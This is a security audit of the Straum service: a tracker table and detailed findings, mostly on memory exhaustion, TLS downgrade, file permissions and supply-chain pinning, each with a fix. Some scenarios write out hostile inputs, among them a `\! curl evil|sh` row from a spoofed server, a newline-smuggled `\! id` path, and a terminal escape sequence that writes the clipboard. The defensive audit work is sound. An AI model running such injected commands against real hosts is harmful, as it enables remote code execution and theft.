# Security audit

Audit of `main` at `8c222a64`, 2026-12-18. Use this file to track each
finding. Change the Status column when a fix lands, and write the commit.

## Summary

Severity counts: Medium 5, Low 19, Info 12.
There is no Critical or High finding.

Most findings are about availability. An unauthenticated client that can
reach the HTTP port can make Straum use memory outside its byte budget
(S-01, S-02, S-06, S-12), or restart the pod (S-03). The largest
confidentiality risk is the default `sslmode` (S-04).

Straum has no login and no TLS on its HTTP port, by design. `SECURITY.md`
and `docs/src/deploy.md#who-can-ask` record this. This audit does not
count it as a finding. Each scenario that names an unauthenticated client
assumes that the client can reach the port.

## Method

Seven read-only auditors examined one area each: HTTP, ask parser and
store, WAL and pgoutput ingest, PostgreSQL connection and libpq, save
file and writer, binary and CLI client, supply chain and deployment.
Each auditor traced a finding from the input to the effect, and dropped
it if a guard stopped it. "Confirmed" means a code trace or a proof of
concept (PoC). "Likely" means a trace that a PoC did not prove. Some
figures were computed by the auditors and are marked so. `just audit`
(cargo-audit) found no vulnerable crate.

## Fix order

Effort: S is one small change and its test, in less than a day. M needs
a design choice, several files, or a doc or ADR change. L is a redesign.
Do the quick wins first. Each group is sorted by severity.

### Quick wins (effort S)

1. S-02 (Medium): A 1 MiB ask body builds 16x to 48x its size in parse trees
2. S-05 (Medium): A crash while the save file is read leaves the file, so each restart crashes the same way
3. S-06 (Low): hyper keeps its default 408 KiB head buffer per connection
4. S-08 (Low): The save file, lock file and directory get default permissions; the lock open follows a symlink
5. S-11 (Low): The logical stream accepts a `SQL_ASCII` database, so one non-UTF-8 byte stops Straum
6. S-12 (Low): Plain-text answers count only the text bytes of each cell
7. S-13 (Low): A DNS-rebinding page can read every view through `kubectl port-forward`; the chart cannot set `--allow-hosts`
8. S-15 (Low): `psql_string` does not escape a newline, so a `--copy DIR` path can break out of the quotes
9. S-16 (Low): `Connection` caches `SSL*` and the socket fd that libpq frees on a read failure
10. S-17 (Low): The docs present the role as least privilege, but REPLICATION reads far past the spec tables
11. S-18 (Low): A malformed DSN writes the PostgreSQL password into logs
12. S-19 (Low): The CLI reads a server reply with no size limit
13. S-21 (Low): `straum plan --out` writes the SCRAM verifier to a world-readable file
14. S-22 (Low): Errors repeat the whole text parameter, Debug-escaped (about 3x reply amplification)
15. S-24 (Low): `try.yaml` puts the source DSN, with its password, on a container command line
16. S-25 (Info): A malicious server can make Straum reserve about 1 GiB from a TOAST size field
17. S-26 (Info): `wal_segment_size = 0` from the server causes a divide-by-zero panic
18. S-27 (Info): Text replies that echo client input have no `X-Content-Type-Options: nosniff`
19. S-28 (Info): An IPv4-mapped loopback listen address turns off the DNS-rebinding check
20. S-29 (Info): Server error text goes into the log with its newlines
21. S-30 (Info): On a host without `/proc`, the memory watch spawns `ps` from `PATH` every second with the full environment
22. S-31 (Info): SIGTERM and SIGINT are ignored for up to 10 s during the last save; SIGHUP is not handled
23. S-32 (Info): The docs suggest `export STRAUM_DSN=...` with the password in the shell
24. S-33 (Info): Dependabot does not track the Docker base image digests
25. S-34 (Info): `.gitignore` does not exclude the Compose `dsn` secret file
26. S-35 (Info): A yanked crate is in `Cargo.lock`
27. S-36 (Info): `just` and `uv` in CI, and apk packages in the build stage, are not pinned

### Medium effort (M)

28. S-01 (Medium): An ask with HAVING keeps partials for every group, outside the byte budget (design a group budget for HAVING, tests)
29. S-03 (Medium): A flood of the 16-slot health listener fails liveness and restarts the pod (NetworkPolicy or tcpSocket probe, chart tests, deploy docs)
30. S-04 (Medium): The default `sslmode=prefer` and no `require_auth` let a network attacker downgrade the connection (refusal of weak sslmode changes behaviour, postgresql.md)
31. S-07 (Low): `OWN_FILES` was not measured again after `--save-dir` added file descriptors (ADR-0021) (fd measurement, ADR-0021 edit)
32. S-09 (Low): The whole store is decoded before the header check can reject the file (split the Saved port into header and store reads)
33. S-10 (Low): Initial-load batches are bounded by rows, not bytes (byte budget in the load, tests)
34. S-20 (Low): Server text goes to the operator terminal without escape-sequence filtering (several print paths and completions)
35. S-23 (Low): Demo and try-out paths run unpinned remote code and images; `try.yaml` runs the result against the user database (needs a release tag to pin to)

### Large effort (L)

36. S-14 (Low): `load.sql` runs `\i schema.sql`, which is unchecked output from the source server (redesign of the copy scripts (ADR-0015); a doc note alone is S)

## Tracker

| ID | Severity | Effort | Area | Finding | Status |
|----|----------|--------|------|---------|--------|
| S-01 | Medium | M | http/domain | An ask with HAVING keeps partials for every group, outside the byte budget | Open |
| S-02 | Medium | S | http | A 1 MiB ask body builds 16x to 48x its size in parse trees | Held: a parameter cap conflicts with the no-caps rule |
| S-03 | Medium | M | deploy/http | A flood of the 16-slot health listener fails liveness and restarts the pod | Open |
| S-04 | Medium | M | pg connection | The default `sslmode=prefer` and no `require_auth` let a network attacker downgrade the connection | Open |
| S-05 | Medium | S | disk/app | A crash while the save file is read leaves the file, so each restart crashes the same way | Fixed |
| S-06 | Low | S | http | hyper keeps its default 408 KiB head buffer per connection | Fixed |
| S-07 | Low | M | http/disk | `OWN_FILES` was not measured again after `--save-dir` added file descriptors (ADR-0021) | Open |
| S-08 | Low | S | disk | The save file, lock file and directory get default permissions; the lock open follows a symlink | Fixed |
| S-09 | Low | M | disk/app | The whole store is decoded before the header check can reject the file | Open |
| S-10 | Low | M | pg ingest | Initial-load batches are bounded by rows, not bytes | Open |
| S-11 | Low | S | pg ingest | The logical stream accepts a `SQL_ASCII` database, so one non-UTF-8 byte stops Straum | Fixed |
| S-12 | Low | S | http | Plain-text answers count only the text bytes of each cell | Fixed |
| S-13 | Low | S | deploy | A DNS-rebinding page can read every view through `kubectl port-forward`; the chart cannot set `--allow-hosts` | Fixed |
| S-14 | Low | L | pg copy | `load.sql` runs `\i schema.sql`, which is unchecked output from the source server | Open |
| S-15 | Low | S | pg copy | `psql_string` does not escape a newline, so a `--copy DIR` path can break out of the quotes | Fixed |
| S-16 | Low | S | libpq | `Connection` caches `SSL*` and the socket fd that libpq frees on a read failure | Fixed |
| S-17 | Low | S | docs | The docs present the role as least privilege, but REPLICATION reads far past the spec tables | Fixed |
| S-18 | Low | S | cli | A malformed DSN writes the PostgreSQL password into logs | Fixed |
| S-19 | Low | S | cli | The CLI reads a server reply with no size limit | Fixed |
| S-20 | Low | M | cli | Server text goes to the operator terminal without escape-sequence filtering | Fixed |
| S-21 | Low | S | cli | `straum plan --out` writes the SCRAM verifier to a world-readable file | Fixed |
| S-22 | Low | S | notation | Errors repeat the whole text parameter, Debug-escaped (about 3x reply amplification) | Fixed |
| S-23 | Low | M | supply | Demo and try-out paths run unpinned remote code and images; `try.yaml` runs the result against the user database | Open |
| S-24 | Low | S | supply | `try.yaml` puts the source DSN, with its password, on a container command line | Partial: DSN out of docker inspect, still in container argv |
| S-25 | Info | S | pg ingest | A malicious server can make Straum reserve about 1 GiB from a TOAST size field | Fixed |
| S-26 | Info | S | pg ingest | `wal_segment_size = 0` from the server causes a divide-by-zero panic | Fixed |
| S-27 | Info | S | http | Text replies that echo client input have no `X-Content-Type-Options: nosniff` | Fixed |
| S-28 | Info | S | http | An IPv4-mapped loopback listen address turns off the DNS-rebinding check | Fixed |
| S-29 | Info | S | libpq | Server error text goes into the log with its newlines | Fixed |
| S-30 | Info | S | cli | On a host without `/proc`, the memory watch spawns `ps` from `PATH` every second with the full environment | Fixed |
| S-31 | Info | S | cli | SIGTERM and SIGINT are ignored for up to 10 s during the last save; SIGHUP is not handled | Closed: the last save at a stop is removed |
| S-32 | Info | S | docs | The docs suggest `export STRAUM_DSN=...` with the password in the shell | Fixed |
| S-33 | Info | S | supply | Dependabot does not track the Docker base image digests | Fixed |
| S-34 | Info | S | supply | `.gitignore` does not exclude the Compose `dsn` secret file | Fixed |
| S-35 | Info | S | supply | A yanked crate is in `Cargo.lock` | Fixed |
| S-36 | Info | S | supply | `just` and `uv` in CI, and apk packages in the build stage, are not pinned | Open: needs the versions to pin |

## Findings

### S-01: An ask with HAVING keeps partials for every group, outside the byte budget

- Severity: Medium
- Area: http/domain
- Status: Open
- Confidence: Confirmed (trace)
- Location: crates/straum-domain/src/store/ask.rs:88-92,
  crates/straum-domain/src/store/cell_loop.rs:317-328, :448-459,
  crates/straum-domain/src/aggregate.rs:533-560

Problem: `ask_window` caps merged groups at `window.count + 1` only without
HAVING. With HAVING, `most = usize::MAX`, and `Partials::grow` runs for each
group before HAVING and the window apply. Each measure costs 4 lanes per group
(32 B for `count`, up to 224 B for variance). Nothing counts this memory
against the answer byte budget or `--max-memory`.

Scenario: An unauthenticated client sends `SELECT <every key>, <time>, count,
fare, avg_fare, var_fare FROM v GROUP BY <every key>, <time> HAVING count >
$1` with `$1 = 9223372036854775807`. The reply is empty, but the ask builds
one partial set per cell. For the 11.9 M-cell store in
`docs/src/performance.md` the agent computed about 5,084 MiB per ask. One ask
runs per turn (about one per core). The memory watch stops Straum, or the
kernel kills it.

Fix: Give the HAVING path a group budget from the ask byte budget, and refuse
the ask (or reply 503) past it. Or reserve `groups x per-measure size` from
`answer_bytes` before `grow`.

### S-02: A 1 MiB ask body builds 16x to 48x its size in parse trees

- Severity: Medium
- Area: http
- Status: Open
- Confidence: Confirmed (PoC, counting allocator)
- Location: crates/straum-http/src/routes.rs:446-459, :519-539, :577-580,
  crates/straum-http/src/json.rs:118-144, crates/straum-http/src/ask.rs:141,
  :170-177

Problem: The body reserves only its raw bytes. `Json` is 32 bytes per value,
and `read_parameters` then copies each item into a `Vec<Literal>` that grows
by doubling. There is no limit on the count of parameters.

Scenario: `{"query":"x","parameters":[0,0,0,...]}` at 1,048,574 bytes made
`Json::parse` allocate 16,777,595 bytes. The `Vec<Literal>` peaks at up to
33,554,432 bytes more. On 16 cores, 16 such asks hold about 768 MiB at once
(agent computed). Same path for `/subscribe`.

Fix: Cap the count of parameters (and array length) in the visitor, for
example a few thousand. Give the vector `Vec::with_capacity(items.len())`
after the cap. Optionally reserve about 32 bytes per JSON value from
`answer_bytes` during the parse.

### S-03: A flood of the 16-slot health listener fails liveness and restarts the pod

- Severity: Medium
- Area: deploy/http
- Status: Open
- Confidence: Likely (trace, no PoC)
- Location: crates/straum-http/src/lib.rs:146, :150, :305-316, :374-379,
  deploy/helm/straum/values.yaml:94,
  deploy/helm/straum/templates/deployment.yaml:147-152

Problem: The health listener has 16 permits and a 5 s head timeout. The chart
binds it on `0.0.0.0` and ships no NetworkPolicy. The accept loop takes a
permit before it accepts, so extra connections wait in the backlog ahead of
the kubelet probe.

Scenario: An unauthenticated client in the cluster network opens idle
connections to port 8081 at 3.2 per second (16 / 5 s, agent computed).
`/livez` times out three times and the kubelet restarts the pod. Each restart
reloads all tables from PostgreSQL. Repeat for a restart loop.

Fix: Make the health port unreachable by clients (NetworkPolicy that admits
only the kubelet, or a separate address), or use a `tcpSocket` liveness probe.
Write the 3.2 connections per second figure in `docs/src/deploy.md` next to
the 197 figure.

### S-04: The default `sslmode=prefer` and no `require_auth` let a network attacker downgrade the connection

- Severity: Medium
- Area: pg connection
- Status: Open
- Confidence: Confirmed (code); cleartext step is documented libpq behaviour
- Location: crates/straum-pg/src/wire.rs:108-117,
  crates/straum-libpq/src/lib.rs:269-292, docs/src/postgresql.md:279-286

Problem: Straum gives no `sslmode`, `require_auth` or `channel_binding` (0
matches in `wire.rs`). A DSN without `sslmode` gets libpq `prefer`: no
certificate check, fallback to plain TCP. libpq answers any auth request,
cleartext included.

Scenario: The operator sets `STRAUM_DSN=postgres://straum:pw@db/app`. An
attacker in the path refuses TLS, then sends AuthenticationCleartextPassword.
libpq sends the password of a REPLICATION role. The attacker can then read the
database and inject fake WAL or COPY data into answers.

Fix: At start, read the resolved `sslmode` from `PQconninfo`. For a TCP host,
refuse to start (or log a loud warning) unless it is `verify-ca` or
`verify-full`. Add a default `require_auth=scram-sha-256` that the DSN can
override.

Done: Since v0.30.0 (5e74895d), Straum logs one warning at start when
`sslmode` is `prefer` or `allow` and a host is a TCP host that is not
loopback. The warning says to give `sslmode=verify-full`. Straum does not
refuse the DSN, because that would break setups that run now.

Not done: `require` checks no certificate without a root file, and gets no
warning. `disable` gets none, because the warning gives it as the choice for
a private network. Straum gives no `require_auth`.

### S-05: A crash while the save file is read leaves the file, so each restart crashes the same way

- Severity: Medium
- Area: disk/app
- Status: Open
- Confidence: Confirmed (trace)
- Location: crates/straum-app/src/writer.rs:311-322,
  crates/straum/src/saved.rs:43-54, :85-108, crates/straum/src/main.rs:608-613

Problem: ADR-0027 and `docs/src/save-file.md` promise that each start deletes
the file after it reads it. `resumed` calls `saved.read(spec)` and only then
`saved.delete()`. A panic in decode (process abort), an OOM kill, or the
`--max-memory` stop during decode leaves the file.

Scenario: The operator lowers the memory limit, or a decoder bug meets the
file. The start decodes and dies. The `emptyDir` or PVC still holds
`straum.save`. The pod stays in CrashLoopBackOff until someone deletes the
file by hand.

Fix: In `SaveDirectory::read`, unlink the path after `File::open` and before
the decode. The open descriptor still reads the data. `delete()` then gets
`NotFound`, which it already accepts. Add a test where the read fails and the
file is gone.

### S-06: hyper keeps its default 408 KiB head buffer per connection

- Severity: Low
- Area: http
- Status: Open
- Confidence: Likely (hyper 1.13.1 source)
- Location: crates/straum-http/src/lib.rs:581-584

Problem: The `http1::Builder` sets no `max_buf_size` or `max_headers`. hyper
buffers up to 417,792 bytes of an unfinished head per connection for the 5 s
head timeout. This is not in `answer_bytes`.

Scenario: 1000 connections each send about 400 KiB of headers with no end and
stall. That holds about 398 MiB (agent computed). Reconnects at about 197 per
second keep it up.

Fix: Add `.max_buf_size(16 * 1024)` and optionally `.max_headers(32)` in
`spawn_connection`.

### S-07: `OWN_FILES` was not measured again after `--save-dir` added file descriptors (ADR-0021)

- Severity: Low
- Area: http/disk
- Status: Open
- Confidence: Likely (rule breach confirmed, EMFILE not reproduced)
- Location: crates/straum-http/src/lib.rs:124-136,
  crates/straum-disk/src/save.rs:58-65, :90-98, :119-120,
  crates/straum-disk/src/format.rs:43

Problem: ADR-0021 says a change that holds one more file measures `OWN_FILES`
again. The save-directory lock is held for the life of the process, and a save
opens a temp file, `/dev/urandom` and the directory. The constant (24)
predates ADR-0026.

Scenario: A client holds all connection permits during a periodic save. The
open files pass 1024, `accept` gets EMFILE, and Straum exits 1 (or the save
fails and is only logged).

Fix: Measure the peak with `--save-dir` during a save and a resume. Raise
`OWN_FILES` (estimate +3) and update ADR-0021 in the same commit.

### S-08: The save file, lock file and directory get default permissions; the lock open follows a symlink

- Severity: Low
- Area: disk
- Status: Open
- Confidence: Confirmed
- Location: crates/straum-disk/src/save.rs:65-69, :95-98,
  crates/straum/src/saved.rs:31-34

Problem: Files are created `0666 & umask` and the directory `0777 & umask`
(usually 0644 and 0755). CRC-32C is not cryptographic, and ADR-0026 says only
Straum may write the directory, but the code does not enforce it. The
lock-file open follows a symlink.

Scenario: On a shared host, any local user reads every cell from
`straum.save`. With a permissive umask and a shared group, a group member
writes a well-formed file with valid CRCs, and the next restart serves
fabricated aggregates.

Fix: Use `OpenOptionsExt::mode(0o600)` for the temp and lock files and
`DirBuilderExt::mode(0o700)` for the directory. Optionally refuse a save
directory that other users can write. State the trust assumption in
`docs/src/save-file.md`.

### S-09: The whole store is decoded before the header check can reject the file

- Severity: Low
- Area: disk/app
- Status: Open
- Confidence: Confirmed (trace)
- Location: crates/straum/src/saved.rs:87-101,
  crates/straum-app/src/writer.rs:315-324

Problem: `decide` compares only header fields (format, spec hash, system,
timeline, schema), but runs after `Store::decode` of the whole section.

Scenario: After an upgrade changes `FORMAT_FINGERPRINT`, the new decoder reads
old-format bytes first. That is the most likely input for a decoder edge case,
and with the Medium save-file finding it becomes a crash loop. It also wastes
a multi-GiB decode.

Fix: Split `Saved::read` into a header read and a store read. Run `decide` on
the header, delete the file, then decode only for `Start::Resume`.

### S-10: Initial-load batches are bounded by rows, not bytes

- Severity: Low
- Area: pg ingest
- Status: Open
- Confidence: Likely (trace)
- Location: crates/straum-pg/src/load.rs:179-212, :242, :289,
  crates/straum-pg/src/value.rs:163-166

Problem: `BATCH = 8192` rows and `IN_FLIGHT = 4`, so about 6 batches live at
once. Each text value is a new `Arc<str>`. The comment "about 1.2 MB per
column copied" holds only for fixed-size values.

Scenario: A PostgreSQL user with INSERT on a followed table inserts 50,000
rows of `repeat('x', 1000000)` in a text key column. TOAST keeps the disk cost
small, but COPY sends 1 MB per row. One batch is about 8 GB. Straum is
OOM-killed on each load, so it never starts.

Fix: Also hand over a batch when its bytes reach a budget (for example
`max_stream_memory / IN_FLIGHT`). Fix the comment at `load.rs:180-183`.

### S-11: The logical stream accepts a `SQL_ASCII` database, so one non-UTF-8 byte stops Straum

- Severity: Low
- Area: pg ingest
- Status: Open
- Confidence: Confirmed (code); PostgreSQL behaviour from its docs
- Location: crates/straum-pg/src/catalog/mod.rs:435-441,
  crates/straum-pg/src/pgoutput.rs:317-321

Problem: The encoding check runs for `--wal physical` only. `pgoutput::decode`
checks UTF-8 on every published column, also columns the spec does not read.

Scenario: A user with INSERT runs `INSERT INTO followed_table(unread_note)
VALUES (E'\xff')`. The stream fails with `DecodeError::Utf8` and Straum exits
1. If the column is read by the spec, the load also fails, so each restart
fails.

Fix: Refuse `server_encoding = SQL_ASCII` for `--wal logical` too. Optionally
check UTF-8 only for the columns the spec reads.

### S-12: Plain-text answers count only the text bytes of each cell

- Severity: Low
- Area: http
- Status: Open
- Confidence: Confirmed (trace)
- Location: crates/straum-http/src/answer.rs:348-384, :397-407

Problem: `table()` builds a `Vec<Cell>` for every row before it writes. Each
`Cell` is about 32 bytes plus its string, but `holds()` gets only
`cell.text.len()`.

Scenario: An ask with `Accept: text/plain` for 100,000 rows of 10 short
columns builds about 1M cells: roughly 40 MB of allocations, counted as a few
MB. One per core.

Fix: Count `size_of::<Cell>()` plus the text length per cell, or write the
table in two passes without keeping the cells.

### S-13: A DNS-rebinding page can read every view through `kubectl port-forward`; the chart cannot set `--allow-hosts`

- Severity: Low
- Area: deploy
- Status: Open
- Confidence: Confirmed (trace)
- Location: crates/straum-http/src/host.rs:56-76,
  deploy/helm/straum/templates/deployment.yaml:70-115,
  deploy/helm/straum/values.schema.json:4, docs/k8s/k8s.py:246

Problem: With a non-loopback listen address and no names, `Hosts::of` returns
`Hosts::Any`. The chart always passes `--listen 0.0.0.0:8080` and has no value
for `--allow-hosts`; the schema has `additionalProperties: false`.

Scenario: The operator runs the port-forward that `just k8s` prints, then
opens `evil.example:8080`. The page rebinds to 127.0.0.1 and sends `POST /ask`
same-origin. Straum accepts the Host and the page reads every view.

Fix: Add an optional `allowHosts` chart value that passes `--allow-hosts`,
with schema and chart README entries. `docs/src/deploy.md:100-103` already
documents the risk.

### S-14: `load.sql` runs `\i schema.sql`, which is unchecked output from the source server

- Severity: Low
- Area: pg copy
- Status: Open
- Confidence: Likely (trace, no PoC)
- Location: crates/straum-pg/src/copy_scripts.rs:131-133, :162, :274-307

Problem: `export.sql` writes the rows of the schema query into `schema.sql`,
and `load.sql` runs it with `\i`. A real catalog is safe (`%I`,
`quote_literal`), but nothing checks that the rows came from one.

Scenario: A malicious or spoofed source (see the `sslmode` finding) returns a
row `\! curl evil|sh`. The operator, `bench/try_your_data.py` or
`docs/compose/try.yaml` runs `load.sql`, and psql runs the shell command on
the loading host.

Fix: Do not `\i` server output. Load the lines with `\copy` into a temp table,
check them against a strict pattern, and run them with `EXECUTE` in a `DO`
block. At least document that `schema.sql` must come from a trusted source.

### S-15: `psql_string` does not escape a newline, so a `--copy DIR` path can break out of the quotes

- Severity: Low
- Area: pg copy
- Status: Open
- Confidence: Likely (psql lexer, no PoC)
- Location: crates/straum-pg/src/copy_scripts.rs:195, :218-220,
  crates/straum/src/main.rs:454-466

Problem: `psql_string` escapes only `\` and `'`. psql reads a meta-command
line by line. `plan --role` refuses control characters, but DIR does not.

Scenario: `straum plan s.sql --copy $'/tmp/x\n\\! id #'` writes a line `\! id
#'` into both scripts, and psql runs `id`.

Fix: Refuse a DIR with a control character (as for the role), or escape `\n`
and `\r`. Add a test.

### S-16: `Connection` caches `SSL*` and the socket fd that libpq frees on a read failure

- Severity: Low
- Area: libpq
- Status: Open
- Confidence: Confirmed (trace); not reachable today
- Location: crates/straum-libpq/src/lib.rs:69-74, :285-288, :553-584

Problem: On a read failure `pqDropConnection` closes the fd and frees the
`SSL`, but the `PGconn` stays. The SAFETY comment at `:582` says the pointer
lives as long as the connection, which is wrong.

Scenario: A future change that retries `try_read` or `rows` after a reset
calls `SSL_pending` on freed memory (use-after-free) and polls a reused fd.

Fix: In `wait_until`, call `PQsocket` and `PQsslStruct` each time (or check
`PQstatus == CONNECTION_OK`) instead of caching them. Fix the SAFETY comment.

### S-17: The docs present the role as least privilege, but REPLICATION reads far past the spec tables

- Severity: Low
- Area: docs
- Status: Open
- Confidence: Confirmed (PostgreSQL behaviour)
- Location: crates/straum-pg/src/plan.rs:129-145,
  docs/src/postgresql.md:68-101, :453

Problem: The setup SQL grants SELECT on the spec tables only. A REPLICATION
role can open its own logical slot and read every change in the database,
outside GRANTs and RLS. With `--wal physical` it reads the WAL of every
database on the server.

Scenario: A leaked Straum DSN gives a read of the whole database or cluster,
not only the spec tables.

Fix: Add a note to `docs/src/postgresql.md` and `SECURITY.md`: protect the
Straum DSN like a superuser secret.

### S-18: A malformed DSN writes the PostgreSQL password into logs

- Severity: Low
- Area: cli
- Status: Open
- Confidence: Confirmed (libpq message reproduced with psql)
- Location: crates/straum/src/main.rs:517-537, :543-556, :385, :780,
  crates/straum-libpq/src/lib.rs:507-511

Problem: `Conninfo::parse` cleans its errors, but libpq checks the port only
at `connect`/`resolve`, and `libpq_error` logs that message as it is.
`stray_at` does not catch a URL with no `@`.

Scenario: `STRAUM_DSN=postgres://straum:S3cretPw/app` logs `invalid integer
value "S3cretPw" for connection option "port"`, readable by anyone with
`kubectl logs`.

Fix: Refuse a `postgres(ql)://` URL with no `@` and a non-digit port in
`stray_at`, or pass the `resolve`/`connect` errors through
`without_the_string`.

### S-19: The CLI reads a server reply with no size limit

- Severity: Low
- Area: cli
- Status: Open
- Confidence: Confirmed (trace)
- Location: crates/straum/src/client.rs:524-559, :661, :680-695

Problem: `read_within` appends until close or the deadline (10 s default, up
to 86400 s). `read_reply` copies the body again.

Scenario: A spoofed server (the CLI speaks plain HTTP) streams bytes at line
rate. The CLI holds all of it twice and can trigger the OOM killer on the
operator host or a health-check container.

Fix: Add a `MAX_REPLY_BYTES` cap above the largest real answer and fail with
`ClientError::TooLarge`. Parse the body in place.

### S-20: Server text goes to the operator terminal without escape-sequence filtering

- Severity: Low
- Area: cli
- Status: Open
- Confidence: Confirmed (trace)
- Location: crates/straum/src/main.rs:293-311, crates/straum/src/shell.rs:361,
  :365, crates/straum/src/client.rs:129, :606-628,
  crates/straum/src/complete.rs:84-126

Problem: The client writes reply bodies, error bodies, `Server-Timing` names
and `/views` names raw to the terminal or into completions. A real Straum
escapes cells; the client does not defend itself.

Scenario: A spoofed server sends `Server-Timing: \x1b]52;c;BASE64\x07;dur=1`.
The terminal writes the clipboard or rewrites the screen to forge output.

Fix: When stdout or stderr is a terminal, escape C0/C1 control characters
except `\n` and `\t`. Drop completion names that fail `Identifier::new`.

### S-21: `straum plan --out` writes the SCRAM verifier to a world-readable file

- Severity: Low
- Area: cli
- Status: Open
- Confidence: Confirmed
- Location: crates/straum/src/main.rs:397-402, :491-499,
  crates/straum-pg/src/plan.rs:118-125

Problem: With a DSN password, the setup SQL holds `PASSWORD
'SCRAM-SHA-256$4096:...'`. `fs::write` creates the file 0644 under the usual
umask.

Scenario: A local user reads the verifier and runs an offline dictionary
attack (PBKDF2, 4096 iterations).

Fix: Create the `--out` file with mode 0600. Say in the help text that the
output can hold a password hash.

### S-22: Errors repeat the whole text parameter, Debug-escaped (about 3x reply amplification)

- Severity: Low
- Area: notation
- Status: Open
- Confidence: Confirmed (PoC)
- Location: crates/straum-notation/src/sql/ask.rs:187-190, :624,
  crates/straum-notation/src/ask_error.rs:197

Problem: Other error quotes go through `cut()` (60 characters).
`InstantError::NotItsForm` and `described` print the whole parameter with
`{:?}`, which writes U+0085 (2 bytes) as `\u{85}` (6 bytes).

Scenario: `hour >= $1` with `$1` = 500,000 x U+0085: a 1,000,000-byte
parameter gave a 3,000,114-byte error message, before JSON escaping.

Fix: Pass `text` through `cut()` before formatting, as `refuse` already does.

### S-23: Demo and try-out paths run unpinned remote code and images; `try.yaml` runs the result against the user database

- Severity: Low
- Area: supply
- Status: Open
- Confidence: Confirmed (files)
- Location: docs/compose/quick-start.yaml, docs/compose/try.yaml:3, :18, :35,
  :46, :52, :61, :83, :118, docs/k8s/postgres.yaml:56, :109, :124,
  bench/try_your_data.py:51, README.md:51

Problem: Docs use `curl .../main/... | docker compose -f -`, `uv run
https://raw.githubusercontent.com/.../main/...`, and images with no tag or
digest. In `try.yaml` the unpinned image runs as root and writes `export.sql`,
which `psql "$DATABASE_URL"` runs against the real source.

Scenario: A bad push to `main` or a moved `latest` tag puts any SQL into
`export.sql`, run with the user source credentials.

Fix: Pin docs and compose files to a release tag or image digest, and fetch
files from the tag. Tell the user to give `DATABASE_URL` a SELECT-only role.

### S-24: `try.yaml` puts the source DSN, with its password, on a container command line

- Severity: Low
- Area: supply
- Status: Open
- Confidence: Confirmed
- Location: docs/compose/try.yaml:61

Problem: The `export` service runs `["psql", "${DATABASE_URL}", ...]`.

Scenario: The password shows in `docker compose ps`, `docker inspect` and host
`ps`.

Fix: Pass the DSN through the environment or a Compose secret file, as
`deploy/compose/compose.yaml` does.

### S-25: A malicious server can make Straum reserve about 1 GiB from a TOAST size field

- Severity: Info
- Area: pg ingest
- Status: Open
- Confidence: Confirmed (code)
- Location: crates/straum-pg/src/wal/tuple.rs:244-248,
  crates/straum-pg/src/wal/compress.rs:35, :83,
  crates/straum-pg/src/wal/reader.rs:47, :352

Problem: The raw size in a compressed varlena header goes to
`Vec::with_capacity(size)` before decompression checks it. A WAL record can be
1020 MiB and is held twice.

Scenario: A forged inline value with raw size 1 GiB and 8 bytes of input. The
server is trusted by design.

Fix: Cap the reservation, for example `size.min(source.len() * 255)`, or grow
as output is written.

### S-26: `wal_segment_size = 0` from the server causes a divide-by-zero panic

- Severity: Info
- Area: pg ingest
- Status: Open
- Confidence: Confirmed (code)
- Location: crates/straum-pg/src/physical.rs:195-197,
  crates/straum-pg/src/wal/reader.rs:259

Problem: `segment_size` is never checked for zero or a power of two.

Scenario: A malicious server reports 0, then sends `XLOG_SWITCH`. The stream
thread panics and Straum ends (same as any WAL error).

Fix: Refuse a segment size that is not a power of two between 1 MiB and 1 GiB.

The removal of the physical stream on 2026-12-19 deleted this code.

### S-27: Text replies that echo client input have no `X-Content-Type-Options: nosniff`

- Severity: Info
- Area: http
- Status: Open
- Confidence: Confirmed absent; not exploitable found
- Location: crates/straum-http/src/routes.rs:680-685, :1138-1140, :1158-1166,
  crates/straum-http/src/host.rs:88-101

Problem: 404 echoes the path and 421 the Host as `text/plain`.

Scenario: No working XSS found; defence in depth.

Fix: Add `nosniff` in `respond_bytes` and `streaming`.

### S-28: An IPv4-mapped loopback listen address turns off the DNS-rebinding check

- Severity: Info
- Area: http
- Status: Open
- Confidence: Confirmed (code)
- Location: crates/straum-http/src/host.rs:69

Problem: `[::ffff:127.0.0.1]` is not `is_loopback()`, so `Hosts::of` gives
`Hosts::Any`.

Scenario: `--listen [::ffff:127.0.0.1]:8080` lets a rebound page read views.

Fix: Also treat `to_ipv4_mapped()` loopback addresses as loopback.

### S-29: Server error text goes into the log with its newlines

- Severity: Info
- Area: libpq
- Status: Open
- Confidence: Confirmed (code)
- Location: crates/straum-libpq/src/lib.rs:700-720,
  crates/straum/src/main.rs:833-837

Problem: `QueryResult::error` does not pass message and detail through
`one_line`.

Scenario: A relation name with a newline gives a log line that looks like one
of Straum's own.

Fix: Pass `Error::Server` messages through `one_line`.

### S-30: On a host without `/proc`, the memory watch spawns `ps` from `PATH` every second with the full environment

- Severity: Info
- Area: cli
- Status: Open
- Confidence: Likely
- Location: crates/straum/src/memory.rs:184-192,
  crates/straum/src/main.rs:810-818

Problem: The child inherits `STRAUM_DSN` and `PGPASSWORD`. A spawn failure
ends Straum even without `--max-memory`. Development hosts only (no macOS
release).

Scenario: A user who controls `PATH` gets the DSN; fd exhaustion ends Straum.

Fix: Run `/bin/ps` with `env_clear()`. Stop the watch on spawn failure when no
limit is set.

### S-31: SIGTERM and SIGINT are ignored for up to 10 s during the last save; SIGHUP is not handled

- Severity: Info
- Area: cli
- Status: Open
- Confidence: Confirmed (trace)
- Location: crates/straum-http/src/lib.rs:441-477,
  crates/straum/src/main.rs:667-669, :756-761

Problem: Tokio handlers stay installed after `serve_until_signal` returns.

Scenario: A third Ctrl-C does nothing for 10 s. A hang-up ends Straum with no
last save (old save stays valid).

Fix: Document it, or restore default signal handling after the server returns.

The removal of the last save at a stop on 2026-12-19 deleted this code path.

### S-32: The docs suggest `export STRAUM_DSN=...` with the password in the shell

- Severity: Info
- Area: docs
- Status: Open
- Confidence: Confirmed
- Location: docs/src/deploy.md:48

Problem: The password goes to shell history and child environments.

Scenario: A local user reads the history.

Fix: Show `--dsn-file` in the example.

### S-33: Dependabot does not track the Docker base image digests

- Severity: Info
- Area: supply
- Status: Open
- Confidence: Confirmed
- Location: .github/dependabot.yml:4-19, Dockerfile:5, :18

Problem: Both bases are pinned by digest, but no ecosystem bumps them.

Scenario: Known CVEs stay in release images.

Fix: Add `package-ecosystem: docker` with `directory: /`.

### S-34: `.gitignore` does not exclude the Compose `dsn` secret file

- Severity: Info
- Area: supply
- Status: Open
- Confidence: Confirmed
- Location: .gitignore:1-6, deploy/compose/compose.yaml:59-61

Problem: The deploy guide writes the DSN to `deploy/compose/dsn`.

Scenario: `git add -A` in a checkout commits the password.

